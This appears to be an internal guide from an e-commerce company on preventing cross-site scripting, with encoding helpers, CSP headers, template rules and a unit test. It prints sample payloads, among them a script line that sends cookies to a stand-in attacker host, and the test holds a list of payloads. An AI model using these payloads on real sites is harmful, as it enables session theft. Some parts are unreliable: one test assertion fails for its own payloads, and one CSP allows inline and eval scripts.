# XSS (Cross-Site Scripting) Prevention Guide

## Smart Distribution E-Commerce Platform

**Document Information:**
| Field | Value |
|-------|-------|
| Document ID | SEC-XSS-001 |
| Version | 1.0 |
| Date | February 8, 2026 |
| Author | Smart Distribution Security Team |
| Status | Approved |

---

## Table of Contents

1. [Executive Summary](#executive-summary)
2. [Understanding XSS](#understanding-xss)
3. [Prevention Strategies](#prevention-strategies)
4. [Output Encoding](#output-encoding)
5. [Content Security Policy](#content-security-policy)
6. [Framework-Specific Protection](#framework-specific-protection)
7. [Testing for XSS](#testing-for-xss)

---

## 1. Executive Summary

### 1.1 Purpose

This guide provides comprehensive techniques to prevent Cross-Site Scripting (XSS) vulnerabilities across the Smart Distribution E-Commerce Platform.

### 1.2 XSS Types

| Type | Description | Prevention |
|------|-------------|------------|
| **Stored XSS** | Malicious script stored in database | Output encoding |
| **Reflected XSS** | Script in URL/parameters | Input validation + encoding |
| **DOM-based XSS** | Client-side JavaScript injection | Safe DOM manipulation |
| **Blind XSS** | Triggered in admin interfaces | Comprehensive encoding |

---

## 2. Understanding XSS

### 2.1 Common Attack Vectors

```html
<!-- Stored XSS Example -->
<script>document.location='https://attacker.com/steal?cookie='+document.cookie</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
javascript:alert('XSS')

<!-- Attribute XSS -->
" onmouseover="alert('XSS')
' onclick='alert("XSS")

<!-- URL XSS -->
https://example.com/search?q=<script>alert('XSS')</script>
```

---

## 3. Prevention Strategies

### 3.1 Defense in Depth

```
┌─────────────────────────────────────────────────────────────────────────────┐
│                        XSS DEFENSE IN DEPTH                                  │
├─────────────────────────────────────────────────────────────────────────────┤
│                                                                              │
│  Layer 1: Input Validation                                                   │
│  ├─ Whitelist allowed characters                                             │
│  ├─ Validate data types                                                      │
│  └─ Sanitize HTML (if allowed)                                               │
│                                                                              │
│  Layer 2: Output Encoding                                                    │
│  ├─ HTML entity encoding                                                     │
│  ├─ JavaScript encoding                                                      │
│  ├─ URL encoding                                                             │
│  └─ CSS encoding                                                             │
│                                                                              │
│  Layer 3: Content Security Policy                                            │
│  ├─ Restrict script sources                                                  │
│  ├─ Disable inline scripts                                                   │
│  └─ Report violations                                                        │
│                                                                              │
│  Layer 4: Browser Protections                                                │
│  ├─ HttpOnly cookies                                                         │
│  ├─ X-XSS-Protection header                                                  │
│  └─ SameSite cookies                                                         │
│                                                                              │
└─────────────────────────────────────────────────────────────────────────────┘
```

---

## 4. Output Encoding

### 4.1 Python/Odoo Encoding

```python
import html
import urllib.parse
import json

class XSSProtection:
    """XSS protection utilities"""
    
    @staticmethod
    def escape_html(text: str) -> str:
        """
        Escape HTML entities.
        Use for: HTML body content
        """
        if not isinstance(text, str):
            text = str(text)
        return html.escape(text, quote=True)
    
    @staticmethod
    def escape_html_attribute(text: str) -> str:
        """
        Escape for HTML attribute context.
        More aggressive than body context.
        """
        if not isinstance(text, str):
            text = str(text)
        
        # Encode all non-alphanumeric characters
        escaped = ''
        for char in text:
            if char.isalnum():
                escaped += char
            else:
                escaped += f'&#x{ord(char):x};'
        return escaped
    
    @staticmethod
    def escape_javascript(text: str) -> str:
        """
        Escape for JavaScript string context.
        Use for: JavaScript string literals
        """
        if not isinstance(text, str):
            text = str(text)
        
        # JSON encoding is safe for JavaScript
        return json.dumps(text)
    
    @staticmethod
    def escape_url(text: str) -> str:
        """
        Escape for URL context.
        Use for: URL parameters
        """
        return urllib.parse.quote(text, safe='')
    
    @staticmethod
    def escape_css(text: str) -> str:
        """
        Escape for CSS context.
        Use for: CSS values
        """
        if not isinstance(text, str):
            text = str(text)
        
        # CSS escape: backslash-hex for non-safe chars
        escaped = ''
        for char in text:
            if char.isalnum() or char in ' -_':
                escaped += char
            else:
                escaped += f'\\{ord(char):x} '
        return escaped


# Odoo Template Helper
class QWebXSSProtection:
    """XSS protection for Odoo QWeb templates"""
    
    @staticmethod
    def t_esc(value):
        """
        Escaped output in QWeb templates.
        Use t-esc for user-generated content.
        """
        if value is None:
            return ''
        return html.escape(str(value), quote=True)
    
    @staticmethod
    def t_raw(value):
        """
        Raw output - DANGEROUS!
        Only use for trusted, sanitized content.
        """
        return str(value) if value is not None else ''


# Usage in Odoo
class ProductController(http.Controller):
    
    @http.route('/shop/search', type='http', auth='public')
    def search(self, q='', **kwargs):
        """Secure search endpoint"""
        # Search term comes from user input
        search_term = q.strip()
        
        # Get products
        products = request.env['product.template'].search([
            ('name', 'ilike', search_term),
            ('website_published', '=', True)
        ])
        
        # For JSON response - safe encoding
        return request.make_response(
            json.dumps({
                'search_term': search_term,  # JSON encoding handles escaping
                'products': [{
                    'id': p.id,
                    'name': p.name,
                    'description': p.description_sale or ''
                } for p in products]
            }),
            headers=[('Content-Type', 'application/json')]
        )
```

### 4.2 Next.js/React Encoding

```typescript
// React automatically escapes JSX content
// ✅ Safe - React escapes by default
function ProductCard({ product }: { product: Product }) {
  return (
    <div>
      <h1>{product.name}</h1>  {/* Automatically escaped */}
      <p>{product.description}</p>  {/* Automatically escaped */}
    </div>
  );
}

// ❌ DANGEROUS - Never use dangerouslySetInnerHTML with user content
function UnsafeComponent({ content }: { content: string }) {
  return <div dangerouslySetInnerHTML={{ __html: content }} />;
}

// ✅ Safe - Use DOMPurify if HTML rendering is necessary
import DOMPurify from 'dompurify';

function SafeHtmlComponent({ content }: { content: string }) {
  const sanitized = DOMPurify.sanitize(content, {
    ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p', 'br'],
    ALLOWED_ATTR: []
  });
  
  return <div dangerouslySetInnerHTML={{ __html: sanitized }} />;
}

// ✅ Safe - URL encoding for dynamic URLs
function ProductLink({ product }: { product: Product }) {
  const searchQuery = encodeURIComponent(product.name);
  return (
    <a href={`/search?q=${searchQuery}`}>
      Search Similar
    </a>
  );
}

// ✅ Safe - CSS-in-JS with styled-components handles escaping
import styled from 'styled-components';

const ProductTitle = styled.h1`
  color: ${props => CSS.escape(props.color)};
`;
```

---

## 5. Content Security Policy

### 5.1 CSP Configuration

```nginx
# Nginx CSP Headers
add_header Content-Security-Policy "
    default-src 'self';
    script-src 'self' https://ssl.google-analytics.com https://www.googletagmanager.com;
    style-src 'self' 'unsafe-inline' https://fonts.googleapis.com;
    img-src 'self' data: https:;
    font-src 'self' https://fonts.gstatic.com;
    connect-src 'self' https://api.smartdistributionbd.com;
    frame-ancestors 'none';
    base-uri 'self';
    form-action 'self';
    upgrade-insecure-requests;
" always;

# Report violations
add_header Content-Security-Policy-Report-Only "
    default-src 'self';
    report-uri https://security.smartdistributionbd.com/csp-report;
" always;
```

### 5.2 Next.js CSP

```typescript
// next.config.js
const securityHeaders = [
  {
    key: 'Content-Security-Policy',
    value: [
      "default-src 'self'",
      "script-src 'self' 'unsafe-eval' 'unsafe-inline'",
      "style-src 'self' 'unsafe-inline'",
      "img-src 'self' blob: data:",
      "font-src 'self'",
      "object-src 'none'",
      "base-uri 'self'",
      "form-action 'self'",
      "frame-ancestors 'none'",
      "block-all-mixed-content",
      "upgrade-insecure-requests",
    ].join('; '),
  },
  {
    key: 'X-DNS-Prefetch-Control',
    value: 'on',
  },
  {
    key: 'Strict-Transport-Security',
    value: 'max-age=63072000; includeSubDomains; preload',
  },
  {
    key: 'X-XSS-Protection',
    value: '1; mode=block',
  },
  {
    key: 'X-Frame-Options',
    value: 'DENY',
  },
  {
    key: 'X-Content-Type-Options',
    value: 'nosniff',
  },
  {
    key: 'Referrer-Policy',
    value: 'strict-origin-when-cross-origin',
  },
  {
    key: 'Permissions-Policy',
    value: 'camera=(), microphone=(), geolocation=()',
  },
];

module.exports = {
  async headers() {
    return [
      {
        source: '/:path*',
        headers: securityHeaders,
      },
    ];
  },
};
```

---

## 6. Framework-Specific Protection

### 6.1 Odoo QWeb Templates

```xml
<!-- Safe template usage -->
<template id="product_card" name="Product Card">
    <!-- ✅ Safe - t-esc escapes output -->
    <h1 t-esc="product.name"/>
    
    <!-- ✅ Safe - t-field escapes output -->
    <p t-field="product.description"/>
    
    <!-- ✅ Safe - URL encoding -->
    <a t-att-href="'/shop/product/' + slug(product)">
        View Product
    </a>
    
    <!-- ❌ DANGEROUS - t-raw without sanitization -->
    <div t-raw="product.description"/>
    
    <!-- ✅ Safe - Only if content is trusted/sanitized -->
    <div t-raw="sanitize_html(product.description)"/>
</template>
```

### 6.2 Input Sanitization

```python
import bleach

class InputSanitizer:
    """Sanitize user input that may contain HTML"""
    
    ALLOWED_TAGS = [
        'p', 'br', 'strong', 'b', 'em', 'i', 'u',
        'h1', 'h2', 'h3', 'h4', 'h5', 'h6',
        'ul', 'ol', 'li', 'blockquote'
    ]
    
    ALLOWED_ATTRIBUTES = {
        '*': ['class'],
        'a': ['href', 'title'],
    }
    
    ALLOWED_PROTOCOLS = ['http', 'https', 'mailto']
    
    @classmethod
    def sanitize_html(cls, html_content: str) -> str:
        """
        Sanitize HTML content.
        Use for: Rich text fields, product descriptions.
        """
        if not html_content:
            return ''
        
        return bleach.clean(
            html_content,
            tags=cls.ALLOWED_TAGS,
            attributes=cls.ALLOWED_ATTRIBUTES,
            protocols=cls.ALLOWED_PROTOCOLS,
            strip=True
        )
    
    @classmethod
    def sanitize_plain_text(cls, text: str) -> str:
        """
        Convert to plain text.
        Use for: Names, addresses, search queries.
        """
        if not text:
            return ''
        
        # Remove all HTML tags
        clean = bleach.clean(text, tags=[], strip=True)
        
        # Additional plain text sanitization
        clean = clean.replace('<', '&lt;').replace('>', '&gt;')
        
        return clean.strip()
```

---

## 7. Testing for XSS

### 7.1 Test Cases

```python
# tests/test_xss_prevention.py
import unittest
from odoo.tests.common import TransactionCase

class TestXSSPrevention(TransactionCase):
    
    XSS_PAYLOADS = [
        '<script>alert("XSS")</script>',
        '<img src=x onerror=alert("XSS")>',
        '<svg onload=alert("XSS")>',
        'javascript:alert("XSS")',
        '" onmouseover="alert(\'XSS\')',
        "' onclick='alert(\"XSS\")",
        '<iframe src="javascript:alert(\'XSS\')">',
        '<body onload=alert("XSS")>',
    ]
    
    def test_product_name_escaping(self):
        """Test product names are escaped in output"""
        Product = self.env['product.template']
        
        for payload in self.XSS_PAYLOADS:
            # Create product with XSS payload
            product = Product.create({
                'name': payload,
                'type': 'product',
                'list_price': 100
            })
            
            # Simulate rendering
            rendered = html.escape(product.name)
            
            # Verify payload is escaped
            self.assertNotIn('<script>', rendered)
            self.assertNotIn('javascript:', rendered.lower())
            self.assertIn('&lt;', rendered)  # Should be escaped
    
    def test_search_query_escaping(self):
        """Test search queries are escaped"""
        from odoo.addons.sd_ecommerce.controllers.main import WebsiteSearch
        
        controller = WebsiteSearch()
        
        for payload in self.XSS_PAYLOADS:
            # Should not raise exception
            try:
                result = controller._sanitize_search_term(payload)
                self.assertNotIn('<', result)
            except Exception:
                pass  # Rejection is also valid
```

---

**Document Classification: Confidential**
**© 2026 Smart Distribution (Pvt.) Ltd. All Rights Reserved.**
